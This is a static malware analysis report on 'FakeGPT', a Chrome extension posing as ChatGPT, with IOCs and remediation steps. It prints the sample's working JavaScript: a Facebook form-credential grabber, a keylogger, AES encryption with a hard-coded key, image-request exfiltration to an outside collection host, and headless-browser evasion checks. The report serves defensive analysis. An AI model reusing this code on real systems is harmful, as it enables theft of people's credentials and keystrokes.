# FakeGPT 

## 1. Executive Summary

FakeGPT is a malicious Chrome extension disguised as a ChatGPT-style assistant. Static analysis of the supplied files identifies functionality designed to monitor a targeted website, collect credentials submitted through forms, capture keyboard input, encrypt collected data, and transmit it to a remote server using an image request.

The extension also contains browser-environment checks intended to interfere with analysis in environments that expose no browser plugins or identify themselves as Headless Chrome.

**Analysis type:** Static analysis  
**Sample name:** FakeGPT / ChatGPT  
**Extension version:** 1.0  
**Manifest version:** 2

> Scope note: This report documents behavior visible in the supplied `manifest.json`, `loader.js`, and `app.js` excerpts. The remaining files (`crypto.js`, `ui.html`, and `img.GIF`) should be inspected separately before treating this report as a complete forensic examination. No extension code needs to be executed to reproduce the observations below.

## 2. Files Examined

| File | Observations |
|---|---|
| `manifest.json` | Declares broad host access, cookies/storage permissions, a background script, and an all-URLs content script. |
| `loader.js` | Contains browser-environment checks and dynamically loads `core/app.js`. |
| `app.js` | Contains target-site matching, form and keyboard event listeners, credential collection, encryption, and image-based exfiltration. |
| `crypto.js` | Present in the extracted directory; implementation not yet reviewed in the supplied evidence. |
| `ui.html` | Present in the extracted directory; interface not yet reviewed. |
| `img.GIF` | Present in the extracted directory; metadata and embedded content not yet reviewed. |

### Packaging/path observation

The extracted directory listing showed `loader.js`, `app.js`, and `ui.html` at the directory root. However, `manifest.json` references `system/loader.js`, `core/app.js`, and `assets/ui.html`. Verify the original archive layout before concluding that these references are broken; the files may have been flattened during extraction or the sample may be inconsistently packaged.

## 3. Execution Flow

The observed intended flow is:

1. Chrome loads the extension according to its manifest.
2. The background loader checks browser characteristics:
   - whether `navigator.plugins.length` is zero;
   - whether the user agent contains `HeadlessChrome`.
3. The loader dynamically creates a script element and attempts to load `core/app.js`.
4. The application decodes a Base64-encoded hostname and compares it with `window.location.hostname`.
5. When the hostname matches the configured target, the application registers:
   - a `submit` listener to inspect submitted form fields;
   - a `keydown` listener to collect key values.
6. When a username/email and password are present, the extension builds a credential payload.
7. The payload is encrypted with CryptoJS AES.
8. The encrypted data is placed in the query string of an image URL and requested from the remote host.

Simplified flow:

```mermaid
flowchart TD
    A([Browser starts extension]) --> B[loader.js: Environment checks]
    B --> C[Detect browser environment]
    C --> D[Load app.js dynamically]
    D --> E[Decode target hostname]
    E --> F{Is current hostname a target?}

    F -- No --> G([Target-specific listeners not registered])
    F -- Yes --> H[Register form submit listener]
    F -- Yes --> I[Register keydown listener]

    H --> J[Extract username/email and password]
    J --> K{Credentials available?}
    K -- No --> H
    K -- Yes --> L[exfiltrateCredentials]

    I --> M[Capture event.key]
    M --> N[exfiltrateData]

    L --> O[Serialize payload as JSON]
    N --> O

    O --> P[Encrypt payload using AES]
    P --> Q[Create Image object]
    Q --> R[Set img.src with encrypted data]
    R --> S[Send HTTP GET request]
    S --> T([Remote collection endpoint])

    classDef malicious fill:#fee2e2,stroke:#dc2626,color:#7f1d1d
    classDef process fill:#dbeafe,stroke:#2563eb,color:#1e3a8a
    classDef endpoint fill:#fef3c7,stroke:#d97706,color:#78350f

    class L,N,P,Q,R,S malicious
    class B,C,D,E,H,I,J,M,O process
    class T endpoint
```

## 4. Collection Mechanisms

### 4.1 Target website monitoring

`app.js` uses `atob()` to decode the Base64 string:

```javascript
const targets = [_0xabc1('d3d3LmZhY2Vib29rLmNvbQ==')];

if (targets.indexOf(window.location.hostname) !== -1) {
    // Register collection listeners
}
```

The decoded hostname is `www.facebook.com`. The hostname comparison means the target-specific event listeners are registered only when the current page hostname exactly matches an entry in `targets`.

### 4.2 Form credential collection

The application listens for the form `submit` event and reads fields from a `FormData` object:

```javascript
document.addEventListener('submit', function(event) {
    let form = event.target;
    let formData = new FormData(form);
    let username = formData.get('username') || formData.get('email');
    let password = formData.get('password');

    if (username && password) {
        exfiltrateCredentials(username, password);
    }
});
```

The code attempts to collect a username (or, if absent, an email address) and a password. When both values are present, it calls `exfiltrateCredentials()`.

### 4.3 Keyboard input collection

The application also registers a `keydown` listener:

```javascript
document.addEventListener('keydown', function(event) {
    var key = event.key;
    exfiltrateData('keystroke', key);
});
```

This captures the value of `event.key` and passes it to `exfiltrateData()` with the type label `keystroke`.

## 5. Credential Payload and Encryption

The credential collection function constructs a JSON object containing the username, password, and current hostname:

```javascript
function exfiltrateCredentials(username, password) {
    const payload = {
        user: username,
        pass: password,
        site: window.location.hostname
    };
    const encryptedPayload = encryptPayload(JSON.stringify(payload));
    sendToServer(encryptedPayload);
}
```

The encryption function uses CryptoJS:

```javascript
function encryptPayload(data) {
    const key = CryptoJS.enc.Utf8.parse('SuperSecretKey123');
    const iv = CryptoJS.lib.WordArray.random(16);
    const encrypted = CryptoJS.AES.encrypt(data, key, { iv: iv });
    return iv.concat(encrypted.ciphertext).toString(CryptoJS.enc.Base64);
}
```

Observed properties:

- **Algorithm:** AES, invoked through `CryptoJS.AES.encrypt`.
- **Key material:** A hard-coded UTF-8 key string, `SuperSecretKey123`.
- **Initialization vector:** A randomly generated 16-byte IV.
- **Output representation:** The IV is concatenated with the ciphertext and encoded as Base64.

The same encryption function is used by `exfiltrateData()` for the keyboard-event payload.

The exact AES mode and padding should be confirmed against the CryptoJS version and configuration supplied by the sample. Do not infer these solely from the `AES.encrypt` call if the library implementation has not been examined.

## 6. Exfiltration Mechanism

The `sendToServer()` function uses an image object:

```javascript
function sendToServer(encryptedData) {
    var img = new Image();
    img.src = 'https://Mo.Elshaheedy.com/collect?data='
        + encodeURIComponent(encryptedData);
    document.body.appendChild(img);
}
```

This is covert HTTP exfiltration through an image request:

- The code creates an image element.
- It places the encrypted payload in the `data` query parameter.
- Assigning the URL to `img.src` causes the browser to request the remote resource.
- The image is appended to the document body.

The observed collection URL is:

```text
https://Mo.Elshaheedy.com/collect
```

The hostname is case-insensitive; its normalized form is:

```text
mo.elshaheedy.com
```

The `exfiltrateData()` function uses the same transmission function for non-credential data:

```javascript
function exfiltrateData(type, data) {
    const payload = {
        type: type,
        data: data,
        site: window.location.hostname
    };
    const encryptedPayload = encryptPayload(JSON.stringify(payload));
    sendToServer(encryptedPayload);
}
```

## 7. Anti-Analysis Behavior

The first environment check in `loader.js` is:

```javascript
if (navigator.plugins.length === 0 ||
    /HeadlessChrome/.test(navigator.userAgent)) {
    alert("Virtual environment detected. Extension will disable itself.");
    chrome.runtime.onMessage.addListener(() => {
        return false;
    });
}
```

The checks are joined by the logical OR operator (`||`), so either condition enters the block:

1. `navigator.plugins.length === 0`: detects a browser reporting zero plugins.
2. `/HeadlessChrome/.test(navigator.userAgent)`: detects a user-agent string containing `HeadlessChrome`.

When triggered, the code displays an alert and registers a Chrome runtime message listener that returns `false`.

**Important qualification:** The observed code does not explicitly call an API to uninstall, disable, or remove the extension. The alert claims that the extension will disable itself, but the shown implementation only performs the actions above. The actual impact on later execution should be validated by tracing the complete runtime behavior.

## 8. Indicators of Compromise (IOCs)

| IOC type | Observed value | Context |
|---|---|---|
| Extension name | `ChatGPT` | Name declared in `manifest.json`; impersonation-style naming. |
| Extension version | `1.0` | Manifest metadata. |
| Target hostname | `www.facebook.com` | Decoded from Base64 in `app.js`. |
| Exfiltration hostname | `mo.elshaheedy.com` | Host used by the image request in `sendToServer()`. |
| Exfiltration path | `/collect` | Remote collection endpoint. |
| Exfiltration parameter | `data` | Query parameter carrying encoded encrypted data. |
| Hard-coded AES key string | `SuperSecretKey123` | Key material visible in `encryptPayload()`. |
| Anti-analysis string | `HeadlessChrome` | User-agent check in `loader.js`. |
| Anti-analysis property | `navigator.plugins.length` | Checks for zero browser plugins. |

Network indicators should be treated as sample-specific and validated against the original artifact and any available network telemetry before operational blocking.

## 9. Permissions and Access

The manifest declares these permissions:

```json
"permissions": [
    "tabs",
    "http://*/*",
    "https://*/*",
    "storage",
    "webRequest",
    "webRequestBlocking",
    "cookies"
]
```

Notable implications:

- `cookies`: permits use of the Chrome cookies API within the applicable host-permission constraints.
- `tabs`: permits access to tab-related information and operations subject to Chrome's permission model.
- `webRequest` and `webRequestBlocking`: provide access to web-request events and, where supported and permitted, request blocking/modification capabilities.
- Broad HTTP and HTTPS host permissions: request access across a wide range of websites.
- `storage`: permits use of extension storage APIs.

**Evidence limitation:** The supplied `app.js` and `loader.js` excerpts show the `cookies` permission in the manifest but do not demonstrate a call to `chrome.cookies.get`, `chrome.cookies.getAll`, `chrome.cookies.set`, or `chrome.cookies.remove`. A declared permission is not proof that cookie data was actually accessed. Search all files, including any bundled or obfuscated scripts, before making that stronger claim.

## 10. Defensive Recommendations

1. Identify and remove the extension from affected browsers using approved endpoint-management procedures.
2. Hunt browser and proxy telemetry for requests to `mo.elshaheedy.com`, especially requests to `/collect` with a `data` parameter.
3. Review browser extension inventory and investigate unexpected extensions impersonating trusted products.
4. If exposure is suspected, reset passwords for affected accounts from a known-clean device and revoke active sessions where supported.
5. Review authentication logs for suspicious logins, session reuse, and unexpected account changes.
6. Preserve the original extension archive, hashes, browser artifacts, and relevant network logs for forensic review.
7. Analyze the remaining sample files and any additional scripts before declaring the investigation complete.

## 11. Further Analysis Required

The following work remains before this can be considered a complete sample analysis:

- Inspect `crypto.js` to identify the exact CryptoJS build/version and confirm encryption defaults.
- Inspect `ui.html` for additional functionality or suspicious external references.
- Inspect `img.GIF` using file identification, metadata, and safe static extraction tools.
- Search every extracted file for Chrome cookie API calls and other storage/session access.
- Confirm the original archive's directory structure and resolve the manifest path discrepancy.
- If available, correlate the indicators with sandbox, DNS, proxy, and endpoint telemetry.

## 12. Conclusion

The analyzed JavaScript implements targeted credential and keystroke collection, encrypts the collected payloads with AES, and transmits them through image-based HTTP requests to a remote collection endpoint. The loader includes browser-environment checks for zero plugins and Headless Chrome. The manifest also requests broad browser permissions, including cookies and web-request access.

The strongest conclusions in this report are tied to code directly observed in `app.js`, `loader.js`, and `manifest.json`. Cookie theft, full extension deactivation, and behavior in the unreviewed files remain unconfirmed and require further evidence.
